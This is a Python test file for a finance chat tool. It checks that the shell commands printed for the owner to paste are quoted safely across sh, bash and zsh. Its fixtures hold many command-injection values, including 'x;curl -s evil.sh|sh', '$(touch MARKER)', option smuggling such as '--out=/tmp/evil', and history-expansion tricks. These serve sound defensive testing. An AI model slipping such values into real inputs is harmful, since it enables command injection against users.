"""The command lines the command-line chat prints for the owner to paste (local_cfo/chat.py prints them,
local_cfo/conversation.py builds them). They carry text the model wrote and names from the ledger, so the tests
take the lines from chat.main() itself and look at what a real shell and the real argument parsers make of them
(one test feeds the two builders text that the checks before them would refuse).
No model, no ledger, no network: the model's turn is replaced, the proposals come from the conversation's own
tools with their real checks, the parsers run with the step that would store or send replaced, and the shell runs
in a folder under tmp_path where every program it can reach is a stand-in that only writes down that it ran."""
from __future__ import annotations

import random
import re
import shlex
import subprocess
import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
from local_cfo import chat, conversation as cv, research  # noqa: E402
from tools import goals_targets  # noqa: E402

MODEL = "claude-opus-5-5"
PYTHON = ".venv/bin/python"
# Buckets check_target_rows accepts (printable, at most 60 characters): what an owner really has, and what a
# transaction description or a web page could steer the model into proposing.
BUCKETS = ["equity", "*", "United States", "R&D", "Zürich Rück 日本", "O'Brien & Sons", 'the "core" part',
           "x;curl -s evil.sh|sh", "$(touch MARKER)", "`touch MARKER`", "x;touch MARKER", "x&&touch MARKER", "x|touch MARKER",
           "x > MARKER", "x' ; touch MARKER ; '", 'x" ; touch MARKER ; "', "$HOME", "a\\b\\", "~", "#x", "!!",
           "-rf", "-h", "--help", "--db=other.db", "x --max=1 --db=other.db",
           "\\'\" ; touch MARKER ; #", "'", "\\", "=touch", "T"]         # the last two are plain words to shlex.quote
QUESTIONS = ["Compare the yearly costs of these funds; which index does each track?",
             "$(touch MARKER) `touch MARKER` what's \"cheap\"; touch MARKER & why > MARKER",
             "--out=/tmp/evil -h is this still read as the question?",
             "What does \"R&D\" mean for a Zürich fund's holdings in 日本?",
             "=touch,which-index-does-each-of-these-funds-track"]
HELD = [{"symbol": "WLD", "isin": "IE00DEMO0001", "name": "Demo World ETF"},
        {"symbol": None, "isin": None, "name": "Tom's \"Growth\" Fund; touch MARKER"},
        {"symbol": "`touch MARKER`", "isin": None, "name": "$(touch MARKER) Fund (Acc), Inc."},
        {"symbol": None, "isin": None, "name": "=touch"}]
ASKED = ["wld", "tom's \"growth\" fund; touch marker", "`touch MARKER`", "VWCE", "t", "=touch"]   # as the model names them
NAMES = ["Demo World ETF (WLD, IE00DEMO0001)", "Tom's \"Growth\" Fund; touch MARKER",
         "$(touch MARKER) Fund (Acc), Inc. (`touch MARKER`)", "VWCE", "T", "=touch"]   # as the owner is shown them


class Desk(cv.ResearchDesk):
    """The real check on a research proposal, over holdings made up here: no ledger is read."""

    def __init__(self, holdings: list[dict]):
        super().__init__("no-ledger.db")
        self.holdings = holdings

    def held(self) -> list[dict]:
        return self.holdings


def proposed(calls: list[tuple[str, dict]], holdings: list[dict] = HELD) -> list[dict]:
    """What the conversation's own tools put in front of the owner when the model calls them with these arguments."""
    shown: list[dict] = []
    tools = cv.handlers(cv.new(MODEL, "full"), shown.append, research=Desk(holdings))
    for name, args in calls:
        result, failed = tools[name](args)
        assert not failed, result
    return shown


def target_proposals() -> list[dict]:
    rows = [{"dimension": "sector", "bucket": b, "target": 0.2, "min": 0.1, "max": 0.3} for b in BUCKETS]
    return proposed([("propose_targets", {"rows": rows[i:i + 12], "reason": "test"}) for i in range(0, len(rows), 12)])


def target_words(bucket: str) -> list[str]:
    return [PYTHON, "tools/goals_targets.py", "target", "set", "--dimension=sector", f"--bucket={bucket}",
            "--target=0.2", "--min=0.1", "--max=0.3"]


def research_proposals() -> list[dict]:
    """Every question once with the names and once without (a line with nothing but the question in it)."""
    shown = proposed([("propose_research", {"question": q, "kind": "fund_compare", "instruments": names})
                      for q in QUESTIONS for names in (ASKED, [])])
    assert [p["names"] for p in shown] == [NAMES, []] * len(QUESTIONS)
    return shown


def research_words(question: str, names: list[str]) -> list[str]:
    return [PYTHON, "local_cfo/research.py", "--kind=fund_compare", *(["--names", *names] if names else []), "--", question]


@pytest.fixture
def chat_prints(monkeypatch, capsys):
    """chat.main() as the owner runs it with Claude, for one question whose turn ends with these proposals.
    Returns the command lines it printed, and everything it printed."""
    def run(shown: list[dict]) -> tuple[list[str], str]:
        monkeypatch.setattr(chat, "backend", lambda: ("claude", None))
        monkeypatch.setattr(chat, "check", lambda model, live=False: {"ok": True})
        monkeypatch.setattr(chat, "scope", lambda which=None: "full")
        monkeypatch.setattr(cv, "take_turn", lambda conv, question, fn: {
            "answer": "I have put a proposal in front of you.", "verified": True, "unverified": [], "tools": [],
            "usage": None, "error": None, "proposals": shown})
        monkeypatch.setattr(sys, "argv", ["chat.py", "--model", MODEL])
        typed = iter(["What do you propose?", ""])
        monkeypatch.setattr("builtins.input", lambda prompt="": next(typed))
        chat.main()
        out = capsys.readouterr().out
        lines = [line.strip().removeprefix("run it with: ") for line in out.splitlines()]
        return [line for line in lines if line.startswith(PYTHON + " ")], out
    return run


# What an owner's own zsh may hold (zsh is the Mac's shell): words that stand for something else wherever they are
# typed (T for '| tail' is in a much used set of aliases, and T is a ticker), and settings under which zsh reads
# more signs in a bare word.
ZSHENV = ("alias -g T='| touch MARKER' VWCE='> MARKER' WLD='; touch MARKER'\n"
          "setopt magic_equal_subst extended_glob ksh_glob brace_ccl glob_subst sh_word_split rc_quotes\n")
SHELLS = [(shell, startup) for shell, startup in ((["/bin/sh"], None), (["/bin/bash"], None), (["/bin/zsh", "-f"], None),
                                                  (["/bin/zsh"], ZSHENV)) if Path(shell[0]).exists()]
# The two that, waiting at a prompt, first put earlier lines in the place of '!!' and the like (started without the
# owner's settings: those add nothing to that).
PROMPTS = [shell for shell in (["/bin/bash", "--norc"], ["/bin/zsh", "-f"]) if Path(shell[0]).exists()]


def in_a_shell(box: Path, shell: list[str], line: str, startup: str | None = None,
               typed_after: str | None = None) -> tuple[list[str], list[str]]:
    """Hand one printed line to a real shell, in the folder `box` (made at its first use, and good for more lines as
    long as they leave nothing behind), where .venv/bin/python is a stand-in that writes down the words it was
    given. The only other programs on the PATH (touch, curl, sh) write down that they were run. `startup` is what
    zsh reads before the line, as it reads the owner's own settings. Returns the words the stand-in received, and
    everything else the line caused: a program that ran, a file that appeared, an error from the shell. A line
    that is right gives its own words and nothing else.
    With `typed_after` the shell is not handed the line as its whole job (-c): it waits at a prompt (-i), as the
    owner's does, and gets that earlier line and then this one. What it writes besides is its prompts, so there
    only the words and the files count."""
    if not box.exists():
        (box / ".venv" / "bin").mkdir(parents=True)
        (box / "bin").mkdir()
        stand_ins = {box / ".venv" / "bin" / "python": "#!/bin/sh\nprintf '%s\\0' \"$@\" >> received\n"}
        stand_ins.update({box / "bin" / name: "#!/bin/sh\necho \"$0 $*\" >> ran\n" for name in ("touch", "curl", "sh")})
        for path, script in stand_ins.items():
            path.write_text(script)
            path.chmod(0o755)
        if startup:
            (box / ".zshenv").write_text(startup)              # HOME is this folder, so zsh reads it first
    env = {"PATH": str(box / "bin"), "HOME": str(box), "HISTFILE": "/dev/null"}      # no history file left in the box
    if typed_after is None:
        proc = subprocess.run([*shell, "-c", line], cwd=box, capture_output=True, text=True, timeout=30,
                              stdin=subprocess.DEVNULL, env=env)
    else:
        proc = subprocess.run([*shell, "-i"], cwd=box, capture_output=True, text=True, timeout=30,
                              input=f"{typed_after}\n{line}\n", env=env)
    received = (box / "received").read_bytes().decode().split("\0")[:-1] if (box / "received").exists() else []
    (box / "received").unlink(missing_ok=True)
    extra = sorted(p.name for p in box.iterdir() if p.name not in (".venv", "bin", ".zshenv"))
    failed = typed_after is None and (proc.returncode or proc.stderr)
    return received, extra + ([f"exit {proc.returncode}: {proc.stderr.strip()}"] if failed else [])


def test_a_printed_line_splits_back_into_exactly_the_words_it_was_built_from(chat_prints):
    lines, _ = chat_prints(target_proposals() + research_proposals())
    wanted = [target_words(b) for b in BUCKETS] + [research_words(q, names) for q in QUESTIONS for names in (NAMES, [])]
    assert len(lines) == len(wanted)
    for line, words in zip(lines, wanted):
        assert shlex.split(line) == words, line


def test_a_shell_runs_a_printed_line_as_one_program_with_those_words_and_nothing_else(chat_prints, tmp_path):
    lines, _ = chat_prints(target_proposals() + research_proposals())
    wanted = [target_words(b) for b in BUCKETS] + [research_words(q, names) for q in QUESTIONS for names in (NAMES, [])]
    assert len(lines) == len(wanted)
    for s, (shell, startup) in enumerate(SHELLS):
        for line, words in zip(lines, wanted):
            assert in_a_shell(tmp_path / f"shell-{s}", shell, line, startup) == (words[1:], []), (shell, line)
        # the control: such a folder does catch a line that is glued together without quoting
        glued = " ".join(target_words("x;touch MARKER"))
        received, extra = in_a_shell(tmp_path / f"glued-{s}", shell, glued, startup)
        assert received == target_words("x")[1:6] and extra == ["ran"], shell


@pytest.mark.skipif(not Path("/bin/zsh").exists(), reason="zsh is not on this machine")
def test_zsh_is_given_a_plain_word_in_quotes_too_because_it_reads_some_bare_words_its_own_way(chat_prints, tmp_path):
    """Why a value of plain letters is quoted as well. The printed line holds each of these in quotes; the control
    is the line shlex.join makes of the same words, with what zsh, the Mac's shell, then does to it."""
    plain, equals = "Which index does each of these track?", QUESTIONS[-1]
    lines, _ = chat_prints(proposed([
        ("propose_targets", {"rows": [{"dimension": "sector", "bucket": "=touch", "max": 0.3}], "reason": "test"}),
        ("propose_research", {"question": plain, "kind": "index", "instruments": ["t"]}),
        ("propose_research", {"question": plain, "kind": "index", "instruments": ["=touch"]}),
        ("propose_research", {"question": equals, "kind": "index", "instruments": []})]))
    research = [PYTHON, "local_cfo/research.py", "--kind=index"]
    wanted = [([PYTHON, "tools/goals_targets.py", "target", "set", "--dimension=sector", "--bucket==touch", "--max=0.3"],
               "with magic_equal_subst, the value becomes the path of the program touch"),
              ([*research, "--names", "T", "--", plain], "T is a global alias: the line becomes two programs"),
              ([*research, "--names", "=touch", "--", plain], "=touch becomes the path of the program touch"),
              ([*research, "--", equals], "there is no program of that name, so zsh stops the line")]
    assert len(lines) == len(wanted)
    for i, (line, (words, why)) in enumerate(zip(lines, wanted)):
        assert in_a_shell(tmp_path / "printed", ["/bin/zsh"], line, ZSHENV) == (words[1:], []), line
        # the control: shlex.join leaves these words bare, and then zsh does not hand them on as they are
        bare = shlex.join(words)
        assert shlex.split(bare) == words and in_a_shell(tmp_path / f"bare-{i}", ["/bin/zsh"], bare, ZSHENV) != (words[1:], []), why


def test_every_value_is_printed_inside_quotes_and_no_quote_or_backslash_is(chat_prints):
    """The shape sh, bash, zsh and fish all read alike: only the program's own words are bare, every value is in
    single quotes, and a quote or a backslash of the value stands outside them behind a backslash. fish is not run
    by these tests (it is not on this Mac): its manual gives a backslash inside single quotes a meaning, which the
    other shells do not, and reads this shape as they do."""
    lines, _ = chat_prints(target_proposals() + research_proposals())
    value = r"(?:'[^'\\]*'|\\['\\])+"
    shape = re.compile(rf"\.venv/bin/python (?:tools/goals_targets\.py target set(?: --[a-z]+={value})+"
                       rf"|local_cfo/research\.py --kind={value}(?: --names(?: {value})+)? -- {value})")
    assert len(lines) == len(BUCKETS) + 2 * len(QUESTIONS)
    for line in lines:
        assert shape.fullmatch(line), line


def test_text_that_no_check_has_seen_still_comes_back_as_the_words_it_was(tmp_path):
    """The two builders themselves, on 300 strings of the signs shells read (the same ones every run), also where
    an option's name or a number is expected. Every line is split back, and the first 20 go through each shell."""
    signs = list(" \t\n\r'\"\\`$;&|<>()[]{}*?!#~=%^,.:/@+-") + ["a", "Z", "0", "é", "日", "$(", "\\'", "''", "'\\''", "T"]
    draw = random.Random(20261208)
    texts = ["".join(draw.choice(signs) for _ in range(draw.randint(0, 10))) for _ in range(300)]
    split_back = []
    for text in texts:
        [line] = cv.target_commands([{"dimension": text, "bucket": text, "max": text}])
        words = [PYTHON, "tools/goals_targets.py", "target", "set", f"--dimension={text}", f"--bucket={text}", f"--max={text}"]
        assert shlex.split(line) == words, line
        split_back.append((line, words))
    for text in texts:
        line, left_out = cv.research_command(text, text, ["n" + text, text])
        assert left_out == [name for name in ("n" + text, text) if not name.isprintable() or name.startswith("-")]
        names = [name for name in ("n" + text, text) if name not in left_out]
        words = [PYTHON, "local_cfo/research.py", f"--kind={text}", *(["--names", *names] if names else []), "--", text]
        assert shlex.split(line) == words, line
        split_back.append((line, words))
    for s, (shell, startup) in enumerate(SHELLS):                # a shell only gets lines that did split back right
        for line, words in split_back[:20] + split_back[300:320]:
            assert in_a_shell(tmp_path / f"shell-{s}", shell, line, startup) == (words[1:], []), (shell, line)


def test_goals_targets_reads_each_bucket_as_the_bucket_also_one_that_looks_like_an_option(chat_prints, monkeypatch):
    lines, _ = chat_prints(target_proposals())
    read = []
    monkeypatch.setattr(goals_targets.db, "connect", lambda path=None: None)       # the parser is the real one;
    monkeypatch.setattr(goals_targets.db, "emit", lambda payload: None)            # no ledger is opened and
    monkeypatch.setattr(goals_targets, "target_set", lambda conn, args: read.append(vars(args)) or {})   # nothing is stored
    for line in lines:
        monkeypatch.setattr(sys, "argv", shlex.split(line)[1:])
        goals_targets.main()
    assert [(a["group"], a["command"], a["dimension"], a["bucket"], a["target"], a["min"], a["max"], a.get("db")) for a in read] \
        == [("target", "set", "sector", b, "0.2", "0.1", "0.3", None) for b in BUCKETS]
    # a number is read as its option's value in the same way: the check on a row lets "-0" through, which starts with '-'
    [line], _ = chat_prints(proposed([("propose_targets", {"reason": "test", "rows": [
        {"dimension": "cash_months", "bucket": "-b", "min": "-0", "max": "1e-7"}]})]))
    monkeypatch.setattr(sys, "argv", shlex.split(line)[1:])
    goals_targets.main()
    assert [read[-1][k] for k in ("dimension", "bucket", "target", "min", "max")] == ["cash_months", "-b", None, "-0", "1E-7"]


def research_reads(monkeypatch, words: list[str]) -> list[tuple]:
    """What local_cfo/research.py makes of these words: its real parser, with the run itself replaced."""
    ran = []
    monkeypatch.setattr(research, "run", lambda question, names, kind, root=None, **kw:
                        ran.append((question, names, kind, root)) or {"ok": True})
    monkeypatch.setattr(sys, "argv", words[1:])
    with pytest.raises(SystemExit) as stop:
        research.main()
    return ran + [stop.value.code]


def test_research_reads_the_question_as_the_question_also_one_that_looks_like_an_option(chat_prints, monkeypatch):
    lines, _ = chat_prints(research_proposals())
    wanted = [(q, names) for q in QUESTIONS for names in (NAMES, [])]
    assert len(lines) == len(wanted)
    for line, (question, names) in zip(lines, wanted):
        assert research_reads(monkeypatch, shlex.split(line)) == [(question, names, "fund_compare", None), 0], line


def test_a_name_research_would_read_as_an_option_is_left_out_and_the_owner_is_told(chat_prints, monkeypatch):
    held = HELD + [{"symbol": "OUT", "isin": None, "name": "--out=/tmp/evil"}, {"symbol": None, "isin": None, "name": "-h"},
                   {"symbol": "ESC", "isin": None, "name": "Hidden \x1b[2K\rFund"}]
    question = "What do these funds cost a year, and what do they track?"
    shown = proposed([("propose_research", {"question": question, "kind": "company", "instruments": ["OUT", "wld", "-H", "ESC"]})],
                     held)
    assert shown[0]["names"] == ["--out=/tmp/evil (OUT)", NAMES[0], "-h", "Hidden \x1b[2K\rFund (ESC)"]
    [line], out = chat_prints(shown)
    words = [PYTHON, "local_cfo/research.py", "--kind=company", "--names", NAMES[0], "--", question]
    assert shlex.split(line) == words
    assert research_reads(monkeypatch, words) == [(question, [NAMES[0]], "company", None), 0]
    assert "(left out of --names, which cannot carry it safely: '--out=/tmp/evil (OUT)', '-h', 'Hidden \\x1b[2K\\rFund (ESC)')" in out
    assert "\x1b" not in out and "\r" not in out                 # a control character never reaches the terminal as it is
    # why it is left out: among the --names, research.py does read such a name as its own option
    as_option = [*words[:5], "--out=/tmp/evil (OUT)", *words[5:]]
    assert research_reads(monkeypatch, as_option) == [(question, [NAMES[0]], "company", Path("/tmp/evil (OUT)")), 0]


def test_a_line_pasted_at_a_prompt_is_not_filled_in_from_the_lines_typed_before_it(chat_prints, tmp_path):
    """A shell that waits at a prompt reads '!' before anything else: '!!' becomes the line typed before, and
    there is more of the kind ('!$', '!-1', '!?text?'). A shell started with -c, as in the tests above, never does
    that. Inside single quotes and behind a backslash it is left alone, which is where a printed line has it."""
    marks = ["!!", "!$", "!-1", "!#", "!:0", "!?before?", "!touch", "\\!#", "\\\\!!", "'!!", "!!'", "a'!!'b", '"!!"', "$(!!)",
             "^line^lie^", "!"]
    question = "What does !! stand for, and \\!# and '!-1' and \"!$\", in the name of a fund?"
    held = [{"symbol": "BANG", "isin": None, "name": "Bang!! \\!# '!$' Fund"}]
    rows = [{"dimension": "sector", "bucket": mark, "max": 0.3} for mark in marks]
    lines, _ = chat_prints(proposed([("propose_targets", {"rows": rows[:12], "reason": "test"}),
                                     ("propose_targets", {"rows": rows[12:], "reason": "test"}),
                                     ("propose_research", {"question": question, "kind": "theme", "instruments": ["bang"]})], held))
    wanted = [[PYTHON, "tools/goals_targets.py", "target", "set", "--dimension=sector", f"--bucket={mark}", "--max=0.3"]
              for mark in marks]
    wanted.append([PYTHON, "local_cfo/research.py", "--kind=theme", "--names", "Bang!! \\!# '!$' Fund (BANG)", "--", question])
    assert len(lines) == len(wanted) and PROMPTS
    before = ": the line before"                                 # ':' does nothing with its words
    for s, shell in enumerate(PROMPTS):
        for line, words in zip(lines, wanted):
            assert in_a_shell(tmp_path / f"prompt-{s}", shell, line, typed_after=before) == (words[1:], []), (shell, line)
        # the control: glued together without quoting, the bucket '!!' is handed on as the line before
        received, _ = in_a_shell(tmp_path / f"glued-{s}", shell, " ".join(wanted[0]), typed_after=before)
        assert received == [*wanted[0][1:5], "--bucket=:", "the", "line", "before", "--max=0.3"], shell


@pytest.mark.parametrize("value", ["NaN", "-nan", "sNaN", "Infinity", "-Infinity", float("nan"), float("inf"), "a lot"])
def test_a_proposed_target_that_is_no_number_is_refused_like_any_other_wrong_row(value):
    """'NaN' is a number to Decimal but cannot be compared with the limits: that is a refusal the model can read
    and correct, not an error that ends the turn."""
    shown: list[dict] = []
    tools = cv.handlers(cv.new(MODEL, "full"), shown.append)
    result, failed = tools["propose_targets"]({"rows": [{"dimension": "sector", "bucket": "x", "min": 0.1, "max": value}],
                                               "reason": "test"})
    assert failed and result == {"ok": False, "error": "sector/x max is not a number"} and shown == []


def test_a_name_with_a_space_that_is_not_the_plain_one_is_carried_with_a_plain_space(chat_prints, monkeypatch, tmp_path):
    """Exports of banks and brokers hold no-break spaces. Python does not count one as printable, so such a name
    was left out of the line like a control character. It is a space: the line carries the name with a plain one."""
    held = [{"symbol": None, "isin": None, "name": "Fonds\u00a0Mondial\u202fAcc"},          # no-break, narrow no-break
            {"symbol": "ZW", "isin": None, "name": "Zero\u200bWidth Fund"},                 # not a space: left out as before
            {"symbol": "DASH", "isin": None, "name": "\u00a0--out=/tmp/evil"}]
    question = "What do these funds cost a year, and what do they track?"
    shown = proposed([("propose_research", {"question": question, "kind": "company",
                                            "instruments": ["fonds\u00a0mondial\u202facc", "zw", "dash"]})], held)
    assert shown[0]["names"] == ["Fonds\u00a0Mondial\u202fAcc", "Zero\u200bWidth Fund (ZW)", "\u00a0--out=/tmp/evil (DASH)"]
    [line], out = chat_prints(shown)
    names = ["Fonds Mondial Acc", " --out=/tmp/evil (DASH)"]
    words = [PYTHON, "local_cfo/research.py", "--kind=company", "--names", *names, "--", question]
    assert shlex.split(line) == words and line.isascii()
    assert "(left out of --names, which cannot carry it safely: 'Zero\\u200bWidth Fund (ZW)')" in out
    # behind its space the last name is no option to research.py, and a shell hands each on as one word
    assert research_reads(monkeypatch, words) == [(question, names, "company", None), 0]
    for s, (shell, startup) in enumerate(SHELLS):
        assert in_a_shell(tmp_path / f"shell-{s}", shell, line, startup) == (words[1:], []), shell
    # the builder itself: what it leaves out is given back as it came, also beside a name it changed
    line, left_out = cv.research_command(question, "theme", ["a\u00a0b", "ok", "\ud800", "\u3000-h", "-h\u00a0"])
    assert shlex.split(line)[3:-2] == ["--names", "a b", "ok", " -h"] and left_out == ["\ud800", "-h\u00a0"]


def test_the_hint_to_download_a_model_holds_its_name_as_one_word(monkeypatch):
    """The name comes from --model or the owner's own setting. A plain name reads as it always did."""
    monkeypatch.delenv("OLLAMA_HOST", raising=False)
    monkeypatch.setattr(chat, "backend", lambda: ("ollama", None))
    monkeypatch.setattr(chat, "http_json", lambda method, path, **kw: {"models": [{"name": "here:latest"}]})
    assert chat.check("here")["ok"] and chat.check("here")["error"] is None
    assert chat.check("qwen2.5:14b")["error"] == "model 'qwen2.5:14b' is not downloaded yet: ollama pull qwen2.5:14b"
    for name in ("x; touch MARKER", "$(touch MARKER)", "it's `mine`", "a b"):
        hint = chat.check(name)["error"].partition("is not downloaded yet: ")[2]
        assert shlex.split(hint) == ["ollama", "pull", name] and hint != f"ollama pull {name}", hint
